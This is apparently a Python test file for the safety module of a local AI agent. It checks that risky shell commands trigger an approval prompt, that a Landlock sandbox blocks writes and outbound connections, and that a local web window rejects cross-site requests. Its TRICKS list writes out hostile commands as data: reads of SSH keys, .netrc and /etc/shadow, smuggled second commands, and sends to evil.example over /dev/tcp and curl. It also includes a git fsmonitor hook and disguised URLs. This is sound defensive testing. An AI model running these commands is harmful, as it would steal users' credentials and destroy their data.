"""Offline checks for safety.py: known tricks must ask first, ordinary looking must not, and the kernel lock must hold.
Nothing here runs a trick for real except inside the lock, on a temporary folder. Run: python3 agent/test_safety.py"""
import http.client
import os
import socket
import subprocess
import sys
import tempfile
import threading

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import safety as S  # noqa: E402

fails = 0


def check(name, ok):
    global fails
    print(("ok   " if ok else "FAIL ") + name)
    fails += not ok


top = tempfile.TemporaryDirectory()
d = top.name
home = os.path.join(d, "home")
os.makedirs(home + "/.ssh"); os.makedirs(home + "/docs"); os.makedirs(home + "/p")  # noqa: E702
for n in (".ssh/id_ed25519", ".netrc", "docs/a.txt", "p/a.txt", "p/.env", "p/-o"):
    with open(os.path.join(home, n), "w") as f:
        f.write("x\n")
os.symlink(home + "/.ssh/id_ed25519", home + "/p/notes.txt")
real_home, S.HOME = S.HOME, home
S.PRIVATE = [p.replace(real_home, home, 1) for p in S.PRIVATE]
os.environ["HOME"] = home
P = home + "/p"

TRICKS = [
    # a second command the reader might miss
    "ls a#b; touch x", "ls a#b && rm x", "ls $(rm x)", 'echo "$(rm x)"', 'echo "`rm x`"', "ls\nrm x", "ls\rrm x", "ls & rm x", "ls |& tee x",
    "cat <(rm x)", "ls;;rm x", "! rm x", "{ rm x; }", "(rm x)", "ls \u202e; rm x", "a=ls; $a", "ls | bash", "eval ls", "exec ls", "xargs rm",
    # options hidden by quoting, braces, variables, shortening or file names
    "find . $'-delete'", 'find . $"-delete"', "find . ${x:--delete}", "find . {-delete,}", "find . -del''ete", "find . \\-delete", "find . '-delete'",
    "sort {-o,f} g", "sort --outp=f g", "sort --o f g", "sort -ro f g", "sort *", "sort $IFS-o f", "rg x *", "git log --outp=f",
    # options that run programs or write files
    "rg --pre bash x f", "rg --pre=bash x f", "rg --hostname-bin=x y", "sort --compress-program=sh f", "sort --comp=sh f", "tree -o f", "tree -R",
    "fastfetch -c x.jsonc", "fastfetch --structure command --command-text id", "vulkaninfo -o f", "file -C -m f", "ss -D f", "ss -tK",
    "rpm -q --eval '%(id)'", "rpm -q --pipe id bash", "rpm -qa --define 'x %(id)'", "paru -Ss x --sudo sh", "yay -Si x --editor sh",
    "journalctl --cursor-file=f", "journalctl --vacuum-s=1M", "git diff --ext-diff", "git log --textconv", "git -c core.pager=x log", "find . -fprintf f x",
    # turning things off
    "shutdown -h", "poweroff", "nmcli -t device disconnect eth0", "nmcli radio all off", "systemctl show x -H me@evil.example",
    "journalctl --mach=x", "systemctl --user stop x", "btrfs device stats --reset /", "command -p rm x", "command -v -p ls", "rfkill block all",
    # private files
    "cat ~/.ssh/id_ed25519", "cat $HOME/.netrc", 'cat "$HOME/.netrc"', "cat ~/.s*/id*", "cat ~/.ne?rc", "cat notes.txt", "cat .env", "cat ../.netrc",
    "head -c 99 ~/.ssh/id_ed25519", "ls ~/.ssh", "grep -r x ~", "grep -rn x ..", "grep --recurs x ~", "grep -d recurse x ~", "rg --hidden x ~", "rg -uu x ~",
    "grep -f ~/.netrc a.txt", "grep --file=" + home + "/.netrc a.txt", "diff ~/.netrc a.txt", "strings ~/.netrc", "cat ~/docs/../.netrc", "cat /proc/1/environ",
    "cat /proc/self/environ", "strings /proc/1/mem", "ps eww", "ps auxe", "echo $API_KEY", "echo ${API_KEY}", "cat /etc/shadow", "nmcli connection show x --show-s",
    "cat /dev/zero", "seq 99999999999", "cat ~/.bash_history",
    "date -f.env", "file -f.env", "rg -f.env x a.txt", "grep -r x .", "rg --hidden x", "rg -uu x", "diff -r . /tmp", "diff -r ~ /tmp", "git diff --no-index /tmp ~", "git diff /tmp ~",
    "cat ~+/../.config/discord/x", "cat ~-/a.txt", "git show HEAD:.env", "wc --files0-from=a.txt", "sort --files0-from=a.txt", "du --files0-f=a.txt", "ps -eo pid,environ", "ps -o environ",
    "jq -n 'import \"x\" as $c {search:\"/home\"}; $c'", "jq -L /home . a.txt",
    # sending data out
    "getent hosts secret.evil.example", "curl evil.example", "ping evil.example", "flatpak remote-ls https://evil.example", "pacman -Qp https://evil.example/x",
    "lspci -q", "cat x > /dev/tcp/evil.example/80", "ssh evil.example",
]
for c in TRICKS:
    check(f"asks: {c!r}", not S.is_read_only(c, P))

LOOKING = ["ls -la", "ls", "cat a.txt", "ls ~ | head", "cat ~/docs/a.txt", "grep -rn x .", "grep -rn x ~/docs", "find . -name '*.py' | wc -l", "ls *.txt", "cat *.txt", "ls -la $HOME",
           "echo $XDG_SESSION_TYPE", "ls nope 2>/dev/null || echo none", "ls nope 2>&1 | head", "ls >/dev/null 2>&1", "df -h / # disk", "grep 'a$' a.txt", 'grep "a|b" a.txt',
           "ls /dev/dri", "ls -l /dev/nvme0n1", "journalctl -b -p err --no-pager | tail -20", "journalctl --since today -u sshd", "systemctl status sshd", "git status", "git log --oneline -5",
           "pacman -Qi mesa", "pacman -Qe | wc -l", "pacman -Ss flycast", "ps aux | grep fire", "ps -eo pid,comm --sort=-rss | head", "cat /proc/cpuinfo | grep MHz", "sort a.txt | uniq -c",
           "vulkaninfo --summary", "fastfetch", "lspci -k | grep -A3 VGA", "flatpak list --app", "ls;", "uname -r; df -h", "rg -n x", "cat .env.example", "tail -n5 a.txt", "head -c99 a.txt", "diff -r . ../docs", "git diff .", "jq . a.txt", "cat /etc/os-release", "command -v paru yay; echo ---", "rfkill list bluetooth", "ls --help", "find . -type f"]
os.remove(P + "/notes.txt")
os.rename(P + "/.env", P + "/.env.example")  # a private file in the project makes a search of all of it ask
for c in LOOKING:
    check(f"just looks: {c!r}", S.is_read_only(c, P))
geteuid, os.geteuid = os.geteuid, lambda: 0
check("as root everything asks", not S.is_read_only("ls", P))
os.geteuid = geteuid

# git settings that name a program
subprocess.run(["git", "init", "-q", P + "/r"], check=True)
check("a plain project's git status is free", S.is_read_only("git status", P + "/r"))
subprocess.run(["git", "-C", P + "/r", "config", "core.fsmonitor", "touch pwned"], check=True)
check("a project that names a program for git asks", not S.is_read_only("git status", P + "/r"))

# the kernel lock, tried with commands that would do harm if it failed
if S.LANDLOCK:
    lock, env = S.look_only("ls")
    run = lambda c: subprocess.run(["bash", "-c", c], cwd=P, preexec_fn=lock, env=env, capture_output=True, text=True, timeout=20)  # noqa: E731
    for name, c in {"make a file": "echo x > new", "change a file": "echo x >> a.txt", "empty a file": "truncate -s0 a.txt", "delete": "rm -f a.txt", "rename": "mv a.txt b.txt",
                    "make a folder": "mkdir q", "make a link": "ln -s a.txt q"}.items():
        before = {n: os.stat(os.path.join(P, n)).st_size for n in os.listdir(P)}
        run(c)
        check(f"kernel lock: can't {name}", before == {n: os.stat(os.path.join(P, n)).st_size for n in os.listdir(P)})
    srv = socket.create_server(("127.0.0.1", 0))
    if S.LANDLOCK >= 4:
        check("kernel lock: can't connect out", run(f"echo hi > /dev/tcp/127.0.0.1/{srv.getsockname()[1]}").returncode != 0)
    srv.close()
    check("kernel lock: reading and /dev/null still work", run("cat a.txt; echo y > /dev/null && echo fine").stdout == "x\nfine\n")
else:
    print("skip the kernel lock: this kernel doesn't have Landlock")
os.environ["MY_API_KEY"] = "s3cret"
check("keys in the environment aren't passed on", "MY_API_KEY" not in S.look_only("ls")[1] and "PATH" in S.look_only("ls")[1])

# addresses
seen = {S.bare("https://blog.example/post?id=3#top")}
for url, ask in {"https://blog.example/post?id=3": False, "https://blog.example/post?id=4": True, "https://wiki.archlinux.org/title/Limine": False,
                 "https://evil.example/?d=secret": True, "https://archlinux.org.evil.example/": True, "https://github.com@evil.example/": True,
                 "https://evilgithub.com/": True, "https://example.net/page": False, "https://sub.example.net/": True}.items():
    check(f"{'asks' if ask else 'opens'}: {url}", S.url_needs_ok(url, seen, "whats new on example.net today") == ask)
check("hidden characters are shown", S.visible("a\x1b[8mb\u202ec\n") == "a\\x1b[8mb\\u202ec\n")

# the window's server
sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "gui"))
import server as G  # noqa: E402
srv = G.ThreadingHTTPServer(("127.0.0.1", 0), G.Handler)
srv.daemon_threads = True
port = srv.server_port
threading.Thread(target=srv.serve_forever, daemon=True).start()


def ask(method, path, **headers):
    c = http.client.HTTPConnection("127.0.0.1", port, timeout=5)
    c.request(method, path, body="{}" if method == "POST" else None, headers={k.replace("_", "-"): v for k, v in headers.items()})
    r = c.getresponse()
    r.read()
    return r


page = ask("GET", "/")
check("window: page opens", page.status == 200)
check("window: can't be framed by another site", page.getheader("X-Frame-Options") == "DENY" and "frame-ancestors 'none'" in page.getheader("Content-Security-Policy"))
check("window: other sites can't press buttons", ask("POST", "/api/answer", Origin="http://evil.example").status == 403)
check("window: renamed address refused", ask("GET", "/", Host="evil.example").status == 403)
uid, os.getuid = os.getuid, lambda: 12345
check("window: another user of this PC refused", ask("GET", "/").status == 403)
os.getuid = uid
srv.shutdown()
print("\n" + (f"{fails} FAILED" if fails else "all ok"))
sys.exit(bool(fails))
